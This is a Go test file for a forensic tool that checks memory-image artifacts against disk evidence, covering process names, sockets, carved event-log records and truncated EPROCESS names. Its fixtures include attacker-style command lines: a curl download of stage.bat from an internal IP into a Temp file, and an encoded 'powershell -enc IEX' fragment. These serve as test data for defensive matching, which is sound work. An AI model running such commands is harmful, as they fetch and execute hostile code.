package novelty

import (
	"fmt"
	"os"
	"strconv"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

// Fixture times. The memory acquisition is at memoryTime; the disk record of
// the same program is deliberately hours away from the process's creation
// time, which is the "name on disk at another time" case the brief asks for.
var (
	memoryProcessTime = time.Date(2026, 10, 21, 9, 5, 40, 0, time.UTC)
	snapshotTime      = time.Date(2026, 10, 21, 10, 0, 0, 0, time.UTC)
)

func memEvent(id, eventType string, at time.Time, extra map[string]string) model.Event {
	return model.Event{
		ID: id, CaseID: "case-1", CollectionID: "mem-1", Host: "HOST-B",
		Timestamp: at, EventType: eventType, ArtifactType: model.ArtifactMemoryAnalysis,
		Parser: "test", Confidence: 0.8, Extra: extra,
	}
}

func diskEvent(id, eventType, artifact string, at time.Time, extra map[string]string) model.Event {
	return model.Event{
		ID: id, CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
		Timestamp: at, EventType: eventType, ArtifactType: artifact,
		Parser: "test", Confidence: 1.0, Extra: extra,
	}
}

func findResult(t *testing.T, results []NoveltyResult, eventID string) NoveltyResult {
	t.Helper()
	for _, r := range results {
		for _, id := range r.EventIDs {
			if id == eventID {
				return r
			}
		}
	}
	t.Fatalf("no novelty result covers memory event %s; results: %+v", eventID, results)
	return NoveltyResult{}
}

func TestCompare_ProcessStatuses(t *testing.T) {
	mem := []model.Event{
		{ID: "m-proc-curl", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST",
			Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
			ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "curl.exe",
			PID: 44304, Extra: map[string]string{"memory_source": "psscan", "evidence_kind": "memory"}},
		{ID: "m-proc-ghost", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST",
			Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
			ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "ghost.exe",
			Extra: map[string]string{"memory_source": "psscan"}},
	}
	disk := []model.Event{
		{ID: "d-pf-curl", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST",
			Timestamp: memoryProcessTime.Add(-3 * time.Hour), EventType: model.EventPrefetchExecution,
			ArtifactType: model.ArtifactPrefetch, ProcessName: "CURL.EXE", Extra: map[string]string{}},
	}

	got := Compare(mem, disk, Options{})
	curl := findResult(t, got, "m-proc-curl")
	if curl.Status != StatusNameOnDiskOtherTime {
		t.Errorf("curl.exe = %s, want %s (disk has CURL.EXE hours away)", curl.Status, StatusNameOnDiskOtherTime)
	}
	if len(curl.DiskEventIDs) != 1 || curl.DiskEventIDs[0] != "d-pf-curl" {
		t.Errorf("curl.exe disk references = %v, want [d-pf-curl]", curl.DiskEventIDs)
	}
	ghost := findResult(t, got, "m-proc-ghost")
	if ghost.Status != StatusMemoryOnly {
		t.Errorf("ghost.exe = %s, want %s", ghost.Status, StatusMemoryOnly)
	}
}

func TestCompare_ProcessInsideWindowIsAlsoOnDisk(t *testing.T) {
	mem := []model.Event{{ID: "m", CaseID: "c", CollectionID: "mem", Timestamp: memoryProcessTime,
		EventType: model.EventProcessCreate, ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "cmd.exe"}}
	disk := []model.Event{{ID: "d", CaseID: "c", CollectionID: "disk", Timestamp: memoryProcessTime.Add(90 * time.Second),
		EventType: model.EventProcessCreate, ArtifactType: model.ArtifactWindowsEventLog, ProcessName: "CMD.EXE"}}

	got := Compare(mem, disk, Options{ProcessWindow: 2 * time.Minute})
	r := findResult(t, got, "m")
	if r.Status != StatusAlsoOnDisk || len(r.DiskEventIDs) != 1 || r.DiskEventIDs[0] != "d" {
		t.Fatalf("cmd.exe within the window = %+v, want also_on_disk with d", r)
	}
}

func TestCompare_BurstCollapsesSocketsIntoOneResult(t *testing.T) {
	var mem []model.Event
	base := time.Date(2026, 10, 21, 8, 58, 0, 0, time.UTC)
	for i := 0; i < 50; i++ {
		mem = append(mem, model.Event{
			ID: fmt.Sprintf("m-sock-%02d", i), CaseID: "c", CollectionID: "mem", Host: "HOST",
			Timestamp: base.Add(time.Duration(i) * 10 * time.Second),
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactMemoryAnalysis,
			ProcessName: "sqlservr.exe", NetworkDest: "10.0.76.131", NetworkDestPort: 50000 + i,
			Extra: map[string]string{"protocol": "UDP", "state": "CLOSED", "timestamp_basis": "socket_created"},
		})
	}
	got := Compare(mem, nil, Options{})
	if len(got) != 1 {
		t.Fatalf("50 sockets in one burst produced %d results, want exactly 1: %+v", len(got), got)
	}
	if got[0].Kind != KindSocketBurst || got[0].Status != StatusMemoryOnly || len(got[0].EventIDs) != 50 {
		t.Fatalf("burst = %+v, want one memory_only socket_burst covering 50 events", got[0])
	}
}

func TestCompare_SingleSocketAlsoOnDisk(t *testing.T) {
	mem := []model.Event{{ID: "m", CaseID: "c", CollectionID: "mem", Timestamp: snapshotTime,
		EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactMemoryAnalysis,
		ProcessName: "curl.exe", NetworkDest: "10.0.76.131", NetworkDestPort: 8443}}
	disk := []model.Event{{ID: "d", CaseID: "c", CollectionID: "disk", Timestamp: snapshotTime.Add(-time.Minute),
		EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactWindowsEventLog,
		ProcessName: "CURL.EXE", NetworkDest: "10.0.76.131", NetworkDestPort: 8443}}
	got := Compare(mem, disk, Options{})
	r := findResult(t, got, "m")
	if r.Status != StatusAlsoOnDisk || len(r.DiskEventIDs) != 1 || r.DiskEventIDs[0] != "d" {
		t.Fatalf("socket = %+v, want also_on_disk with d", r)
	}
}

func TestCompare_EvtxRecords(t *testing.T) {
	mem := []model.Event{
		{ID: "m-150", CaseID: "c", CollectionID: "mem", Timestamp: snapshotTime,
			EventType: "memory_evtx_record", ArtifactType: model.ArtifactMemoryAnalysis,
			Extra: map[string]string{"evtx_channel": "Security", "evtx_record_id": "150", "evtx_event_id": "4624", "carved_from_memory": "true"}},
		{ID: "m-250", CaseID: "c", CollectionID: "mem", Timestamp: snapshotTime,
			EventType: "memory_evtx_record", ArtifactType: model.ArtifactMemoryAnalysis,
			Extra: map[string]string{"evtx_channel": "Security", "evtx_record_id": "250", "evtx_event_id": "4624", "carved_from_memory": "true"}},
	}
	disk := []model.Event{{ID: "d-150", CaseID: "c", CollectionID: "disk", Timestamp: snapshotTime.Add(-time.Hour),
		EventType: model.EventLogonSuccess, EventID: 4624, Provider: "Security",
		ArtifactType: model.ArtifactWindowsEventLog,
		Extra:        map[string]string{"evtx_channel": "Security", "evtx_record_id": "150", "evtx_event_id": "4624"}}}

	got := Compare(mem, disk, Options{})
	if r := findResult(t, got, "m-150"); r.Status != StatusAlsoOnDisk || len(r.DiskEventIDs) != 1 || r.DiskEventIDs[0] != "d-150" {
		t.Errorf("carved record 150 = %+v, want also_on_disk with d-150", r)
	}
	if r := findResult(t, got, "m-250"); r.Status != StatusMemoryOnly {
		t.Errorf("carved record 250 = %s, want memory_only", r.Status)
	}
}

func TestCompare_StringIndicators(t *testing.T) {
	mem := []model.Event{
		{ID: "m-dom-yes", CaseID: "c", CollectionID: "mem", Timestamp: snapshotTime,
			EventType: "memory_string_indicator", ArtifactType: model.ArtifactMemoryAnalysis,
			Extra: map[string]string{"kind": "domain", "indicator": "host-c.corp.example"}},
		{ID: "m-dom-no", CaseID: "c", CollectionID: "mem", Timestamp: snapshotTime,
			EventType: "memory_string_indicator", ArtifactType: model.ArtifactMemoryAnalysis,
			Extra: map[string]string{"kind": "domain", "indicator": "not-in-disk.example"}},
		{ID: "m-file", CaseID: "c", CollectionID: "mem", Timestamp: snapshotTime,
			EventType: "memory_string_indicator", ArtifactType: model.ArtifactMemoryAnalysis,
			Extra: map[string]string{"kind": "filename", "indicator": "payload1.txt"}},
	}
	disk := []model.Event{
		{ID: "d-cmd", CaseID: "c", CollectionID: "disk", Timestamp: snapshotTime.Add(-time.Hour),
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactWindowsEventLog,
			CommandLine: `nslookup HOST-C.corp.example 10.0.76.131`, Extra: map[string]string{}},
		{ID: "d-file", CaseID: "c", CollectionID: "disk", Timestamp: snapshotTime.Add(-time.Hour),
			EventType: model.EventFilesystemCreated, ArtifactType: model.ArtifactMFT,
			FilePath: `C:\Windows\Temp\PAYLOAD1.TXT`, Extra: map[string]string{}},
	}

	got := Compare(mem, disk, Options{})
	if r := findResult(t, got, "m-dom-yes"); r.Status != StatusAlsoOnDisk || r.DiskEventIDs[0] != "d-cmd" {
		t.Errorf("domain present on disk = %+v, want also_on_disk with d-cmd", r)
	}
	if r := findResult(t, got, "m-dom-no"); r.Status != StatusMemoryOnly {
		t.Errorf("domain absent from disk = %s, want memory_only", r.Status)
	}
	if r := findResult(t, got, "m-file"); r.Status != StatusAlsoOnDisk || r.DiskEventIDs[0] != "d-file" {
		t.Errorf("filename present on disk = %+v, want also_on_disk with d-file", r)
	}
}

func TestCompare_CommandFragments(t *testing.T) {
	mem := []model.Event{
		{ID: "m-cmd-yes", CaseID: "c", CollectionID: "mem", Timestamp: snapshotTime,
			EventType: "memory_command_fragment", ArtifactType: model.ArtifactMemoryAnalysis,
			CommandLine: `curl.exe  -o C:\Windows\Temp\payload1.txt http://10.0.76.131:8443/stage.bat`},
		{ID: "m-cmd-no", CaseID: "c", CollectionID: "mem", Timestamp: snapshotTime,
			EventType: "memory_command_fragment", ArtifactType: model.ArtifactMemoryAnalysis,
			CommandLine: `powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=`},
	}
	disk := []model.Event{
		{ID: "d-cmd", CaseID: "c", CollectionID: "disk", Timestamp: snapshotTime.Add(-2 * time.Hour),
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactWindowsEventLog,
			CommandLine: `C:\Windows\System32\curl.exe -o C:\Windows\Temp\payload1.txt http://10.0.76.131:8443/stage.bat`},
	}
	got := Compare(mem, disk, Options{})
	if r := findResult(t, got, "m-cmd-yes"); r.Status != StatusAlsoOnDisk || r.DiskEventIDs[0] != "d-cmd" {
		t.Errorf("command present on disk = %+v, want also_on_disk with d-cmd", r)
	}
	if r := findResult(t, got, "m-cmd-no"); r.Status != StatusMemoryOnly {
		t.Errorf("command absent from disk = %s, want memory_only", r.Status)
	}
}

func TestCompare_IgnoresMemoryEventsOnTheDiskSide(t *testing.T) {
	mem := []model.Event{{ID: "m", CaseID: "c", CollectionID: "mem", Timestamp: memoryProcessTime,
		EventType: model.EventProcessCreate, ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "curl.exe"}}
	disk := []model.Event{{ID: "d-mem", CaseID: "c", CollectionID: "mem2", Timestamp: memoryProcessTime,
		EventType: model.EventProcessCreate, ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "curl.exe"}}
	got := Compare(mem, disk, Options{})
	if r := findResult(t, got, "m"); r.Status != StatusMemoryOnly {
		t.Fatalf("a memory event handed in as disk evidence must not match: %+v", r)
	}
}

func TestOptions_Defaults(t *testing.T) {
	got := Options{}.withDefaults()
	if got.ProcessWindow != 2*time.Minute {
		t.Errorf("ProcessWindow default = %s, want 2m", got.ProcessWindow)
	}
	if got.BurstWindow <= 0 || got.BurstMin < 2 {
		t.Errorf("burst defaults = %s/%d, want a positive window and at least 2 sockets", got.BurstWindow, got.BurstMin)
	}
	if got.TokenSimilarity != 0.8 {
		t.Errorf("TokenSimilarity default = %v, want 0.8", got.TokenSimilarity)
	}
}

// TestCompare_MillionDiskEvents is the scale check the brief asks for: one
// million synthetic disk events must be indexed and compared in under a
// minute. It is opt-in because it is a measurement, not a correctness test.
func TestCompare_MillionDiskEvents(t *testing.T) {
	if os.Getenv("TRACEFALL_NOVELTY_PERF") == "" {
		t.Skip("set TRACEFALL_NOVELTY_PERF=1 to run the one-million-event measurement")
	}
	mem := []model.Event{
		{ID: "m-proc", CaseID: "c", CollectionID: "mem", Timestamp: memoryProcessTime,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "curl.exe"},
		{ID: "m-ind", CaseID: "c", CollectionID: "mem", Timestamp: snapshotTime,
			EventType: "memory_string_indicator", ArtifactType: model.ArtifactMemoryAnalysis,
			Extra: map[string]string{"kind": "domain", "indicator": "needle.example"}},
	}
	req := Extract(mem, Options{})
	ix := NewIndex(Options{}, req.IndicatorPatterns())
	start := time.Now()
	for i := 0; i < 1_000_000; i++ {
		e := model.Event{
			ID: "d-" + strconv.Itoa(i), CaseID: "c", CollectionID: "disk",
			Timestamp: memoryProcessTime.Add(time.Duration(i) * time.Millisecond),
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactWindowsEventLog,
			ProcessName: "svc" + strconv.Itoa(i%50) + ".exe",
			FilePath:    `C:\ProgramData\app\file` + strconv.Itoa(i%1000) + `.dat`,
			Extra:       map[string]string{},
		}
		if i%1000 == 0 {
			e.CommandLine = "cmd.exe /c echo " + strconv.Itoa(i)
			e.ProcessName = "cmd.exe"
		}
		ix.Add(e)
	}
	res := ix.Results(req)
	elapsed := time.Since(start)
	t.Logf("indexed and compared 1,000,000 disk events in %s; %d results", elapsed, len(res))
	if elapsed > 60*time.Second {
		t.Fatalf("1,000,000-event comparison took %s, over the 60s target", elapsed)
	}
}

// ---------------------------------------------------------------- truncated names

// An EPROCESS ImageFileName is a 15-byte buffer the kernel fills with at most
// 14 characters plus a NUL. A process whose image name does not fit is
// recorded cut off, with no complete .exe. The disk side records the full
// name, so exact comparison reports the process as memory-only. These tests
// pin the prefix fallback and the cases where it must stay off or be reported
// as ambiguous.

func TestCompare_TruncatedImageNameMatchesDiskPrefix(t *testing.T) {
	cases := []struct {
		label    string
		memName  string
		diskName string
		pid      int64
	}{
		{"14-character EPROCESS clip", "gc_extension_s", "GC_EXTENSION_SERVICE.EXE", 14412},
		{"15-character EPROCESS clip", "MpDefenderCoreS", "MpDefenderCoreService.exe", 5712},
	}
	for _, tc := range cases {
		t.Run(tc.label, func(t *testing.T) {
			mem := []model.Event{{
				ID: "m", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST-B",
				Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
				ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: tc.memName, PID: tc.pid,
				Extra: map[string]string{"memory_source": "psscan", "image_file_name": tc.memName},
			}}
			disk := []model.Event{diskEvent("d", model.EventPrefetchExecution, model.ArtifactPrefetch,
				memoryProcessTime.Add(-3*time.Hour), map[string]string{})}
			disk[0].ProcessName = tc.diskName

			r := findResult(t, Compare(mem, disk, Options{}), "m")
			if r.Status != StatusNameOnDiskOtherTime {
				t.Fatalf("truncated %q against disk %q = %s, want %s with a prefix note",
					tc.memName, tc.diskName, r.Status, StatusNameOnDiskOtherTime)
			}
			if len(r.DiskEventIDs) != 1 || r.DiskEventIDs[0] != "d" {
				t.Errorf("disk references = %v, want [d]", r.DiskEventIDs)
			}
			note := strings.ToLower(r.Note)
			if !strings.Contains(note, "truncat") {
				t.Errorf("note %q does not say the EPROCESS name was truncated", r.Note)
			}
			if !strings.Contains(note, normalizeImage(tc.diskName)) {
				t.Errorf("note %q does not name the disk image %q it was matched to", r.Note, normalizeImage(tc.diskName))
			}
		})
	}
}

func TestCompare_TruncatedNameExactDiskMatchWinsOverLongerPrefix(t *testing.T) {
	mem := []model.Event{{
		ID: "m", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST-B",
		Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
		ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "gc_extension_s", PID: 14412,
	}}
	disk := []model.Event{
		{ID: "d-exact", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
			Timestamp: memoryProcessTime.Add(-3 * time.Hour), EventType: model.EventPrefetchExecution,
			ArtifactType: model.ArtifactPrefetch, ProcessName: "gc_extension_s.exe"},
		{ID: "d-longer", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
			Timestamp: memoryProcessTime.Add(-3 * time.Hour), EventType: model.EventPrefetchExecution,
			ArtifactType: model.ArtifactPrefetch, ProcessName: "gc_extension_service.exe"},
	}

	r := findResult(t, Compare(mem, disk, Options{}), "m")
	if r.Status != StatusNameOnDiskOtherTime {
		t.Fatalf("exact disk name with a longer prefix candidate = %s, want %s", r.Status, StatusNameOnDiskOtherTime)
	}
	if len(r.DiskEventIDs) != 1 || r.DiskEventIDs[0] != "d-exact" {
		t.Errorf("disk references = %v, want only the exact match [d-exact]", r.DiskEventIDs)
	}
	if strings.Contains(strings.ToLower(r.Note), "truncat") {
		t.Errorf("an exact disk name needs no prefix note, but the note says %q", r.Note)
	}
}

func TestCompare_TruncatedImageNameInsideWindowIsAlsoOnDisk(t *testing.T) {
	mem := []model.Event{{
		ID: "m", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST-B",
		Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
		ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "gc_extension_s", PID: 14412,
	}}
	disk := []model.Event{{
		ID: "d", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
		Timestamp: memoryProcessTime.Add(90 * time.Second), EventType: model.EventProcessCreate,
		ArtifactType: model.ArtifactWindowsEventLog, ProcessName: "GC_EXTENSION_SERVICE.EXE",
	}}

	r := findResult(t, Compare(mem, disk, Options{}), "m")
	if r.Status != StatusAlsoOnDisk {
		t.Fatalf("truncated name inside the window = %s, want %s", r.Status, StatusAlsoOnDisk)
	}
	if !strings.Contains(strings.ToLower(r.Note), "truncat") {
		t.Errorf("also_on_disk note %q does not say the prefix match came from a truncated name", r.Note)
	}
	if len(r.DiskEventIDs) != 1 || r.DiskEventIDs[0] != "d" {
		t.Errorf("disk references = %v, want [d]", r.DiskEventIDs)
	}
}

func TestCompare_TruncatedImageNameWithoutDiskPrefixStaysMemoryOnly(t *testing.T) {
	mem := []model.Event{{
		ID: "m", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST-B",
		Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
		ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "abcdefghijklmn", PID: 7000,
	}}
	disk := []model.Event{{
		ID: "d", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
		Timestamp: memoryProcessTime.Add(-time.Hour), EventType: model.EventPrefetchExecution,
		ArtifactType: model.ArtifactPrefetch, ProcessName: "svchost.exe",
	}}

	r := findResult(t, Compare(mem, disk, Options{}), "m")
	if r.Status != StatusMemoryOnly {
		t.Fatalf("truncated name with no disk prefix = %s, want %s", r.Status, StatusMemoryOnly)
	}
}

func TestCompare_TruncatedImageNameAmbiguousPrefixIsReported(t *testing.T) {
	mem := []model.Event{{
		ID: "m", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST-B",
		Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
		ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "abcdefghijklmn", PID: 7001,
	}}
	disk := []model.Event{
		{ID: "d1", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
			Timestamp: memoryProcessTime.Add(-time.Hour), EventType: model.EventPrefetchExecution,
			ArtifactType: model.ArtifactPrefetch, ProcessName: "abcdefghijklmnop.exe"},
		{ID: "d2", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
			Timestamp: memoryProcessTime.Add(-2 * time.Hour), EventType: model.EventPrefetchExecution,
			ArtifactType: model.ArtifactPrefetch, ProcessName: "abcdefghijklmnxyz.exe"},
	}

	r := findResult(t, Compare(mem, disk, Options{}), "m")
	if r.Status != StatusUncomparable {
		t.Fatalf("ambiguous prefix = %s, want %s (never memory_only, never a silent pick)", r.Status, StatusUncomparable)
	}
	note := strings.ToLower(r.Note)
	for _, candidate := range []string{"abcdefghijklmnop", "abcdefghijklmnxyz"} {
		if !strings.Contains(note, candidate) {
			t.Errorf("ambiguous note %q does not list candidate %q", r.Note, candidate)
		}
	}
}

func TestCompare_ShortImageNameDoesNotPrefixMatch(t *testing.T) {
	mem := []model.Event{{
		ID: "m", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST-B",
		Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
		ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "gc_extension", PID: 14413,
	}}
	disk := []model.Event{{
		ID: "d", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
		Timestamp: memoryProcessTime.Add(-time.Hour), EventType: model.EventPrefetchExecution,
		ArtifactType: model.ArtifactPrefetch, ProcessName: "gc_extension_service.exe",
	}}

	r := findResult(t, Compare(mem, disk, Options{}), "m")
	if r.Status != StatusMemoryOnly {
		t.Fatalf("a 12-character name must keep exact matching, got %s with note %q", r.Status, r.Note)
	}
}

func TestCompare_FullImagePathTakesPrecedenceOverTruncatedName(t *testing.T) {
	mem := []model.Event{{
		ID: "m", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST-B",
		Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
		ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "gc_extension_s", PID: 14412,
		ProcessPath: `C:\Program Files\AzureConnectedMachineAgent\gc_extension_service.exe`,
		Extra:       map[string]string{"image_file_name": "gc_extension_s", "memory_source": "pslist"},
	}}
	disk := []model.Event{{
		ID: "d", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
		Timestamp: memoryProcessTime.Add(-3 * time.Hour), EventType: model.EventPrefetchExecution,
		ArtifactType: model.ArtifactPrefetch, ProcessName: "GC_EXTENSION_SERVICE.EXE",
	}}

	r := findResult(t, Compare(mem, disk, Options{}), "m")
	if r.Status != StatusNameOnDiskOtherTime {
		t.Fatalf("full ProcessPath = %s, want %s", r.Status, StatusNameOnDiskOtherTime)
	}
	if strings.Contains(strings.ToLower(r.Note), "truncat") {
		t.Errorf("a full image path needs no prefix fallback, but the note says %q", r.Note)
	}
}

func TestCompare_LongImagePathInExtraIsUsedBeforeTruncatedName(t *testing.T) {
	mem := []model.Event{{
		ID: "m", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST-B",
		Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
		ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "gc_extension_s", PID: 14412,
		Extra: map[string]string{
			"image_file_name": "gc_extension_s",
			"image_path":      `C:\Program Files\AzureConnectedMachineAgent\gc_extension_service.exe`,
		},
	}}
	disk := []model.Event{{
		ID: "d", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
		Timestamp: memoryProcessTime.Add(-3 * time.Hour), EventType: model.EventPrefetchExecution,
		ArtifactType: model.ArtifactPrefetch, ProcessName: "GC_EXTENSION_SERVICE.EXE",
	}}

	r := findResult(t, Compare(mem, disk, Options{}), "m")
	if r.Status != StatusNameOnDiskOtherTime {
		t.Fatalf("long image_path = %s, want %s", r.Status, StatusNameOnDiskOtherTime)
	}
	if strings.Contains(strings.ToLower(r.Note), "truncat") {
		t.Errorf("a long image path needs no prefix fallback, but the note says %q", r.Note)
	}
}

func TestCompare_LongImageFileNameInExtraIsUsedBeforeTruncatedName(t *testing.T) {
	mem := []model.Event{{
		ID: "m", CaseID: "case-1", CollectionID: "mem-1", Host: "HOST-B",
		Timestamp: memoryProcessTime, EventType: model.EventProcessCreate,
		ArtifactType: model.ArtifactMemoryAnalysis, ProcessName: "gc_extension_s", PID: 14412,
		Extra: map[string]string{"image_file_name": "gc_extension_service.exe"},
	}}
	disk := []model.Event{{
		ID: "d", CaseID: "case-1", CollectionID: "disk-1", Host: "HOST-B",
		Timestamp: memoryProcessTime.Add(-3 * time.Hour), EventType: model.EventPrefetchExecution,
		ArtifactType: model.ArtifactPrefetch, ProcessName: "GC_EXTENSION_SERVICE.EXE",
	}}

	r := findResult(t, Compare(mem, disk, Options{}), "m")
	if r.Status != StatusNameOnDiskOtherTime {
		t.Fatalf("long image_file_name = %s, want %s", r.Status, StatusNameOnDiskOtherTime)
	}
	if strings.Contains(strings.ToLower(r.Note), "truncat") {
		t.Errorf("a long image_file_name needs no prefix fallback, but the note says %q", r.Note)
	}
}
